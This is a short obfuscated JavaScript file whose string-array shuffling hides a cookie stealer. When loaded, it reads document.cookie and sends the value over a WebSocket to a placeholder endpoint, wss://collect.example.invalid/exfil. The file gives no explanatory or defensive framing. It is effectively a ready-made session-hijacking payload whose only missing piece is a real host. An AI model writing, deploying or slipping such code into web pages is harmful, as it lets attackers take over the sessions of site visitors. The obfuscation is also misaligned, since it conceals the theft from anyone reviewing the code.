function _0x8a1c() {
  var _0x5c21f0 = [
    "send",
    "://collect.example.invalid/exfil",
    "42",
    "cookie",
    "wss",
    "WebSocket"
  ];
  _0x8a1c = function () {
    return _0x5c21f0;
  };
  return _0x8a1c();
}
function _0x4d1e(_0x1102a0, _0x29f10b) {
  var _0x2c44e1 = _0x8a1c();
  return (
    (_0x4d1e = function (_0x31a8c2, _0x18e044) {
      _0x31a8c2 = _0x31a8c2 - 0x0;
      var _0x9f04 = _0x2c44e1[_0x31a8c2];
      return _0x9f04;
    }),
    _0x4d1e(_0x1102a0, _0x29f10b)
  );
}
(function (_0x4a21c0, _0x38d911) {
  var _0x5f01b2 = _0x4a21c0();
  while (true) {
    try {
      var _0x7e12a0 = parseInt(_0x4d1e(0x0));
      if (_0x7e12a0 === _0x38d911) break;
      else _0x5f01b2.push(_0x5f01b2.shift());
    } catch (_0x2201aa) {
      _0x5f01b2.push(_0x5f01b2.shift());
    }
  }
})(_0x8a1c, 0x2a);
function collectSession() {
  var data = document[_0x4d1e(0x1)];
  if (data && data.length > 0x0) {
    var ws = new globalThis[_0x4d1e(0x3)](_0x4d1e(0x2) + _0x4d1e(0x5));
    ws[_0x4d1e(0x4)](data);
  }
}
collectSession();
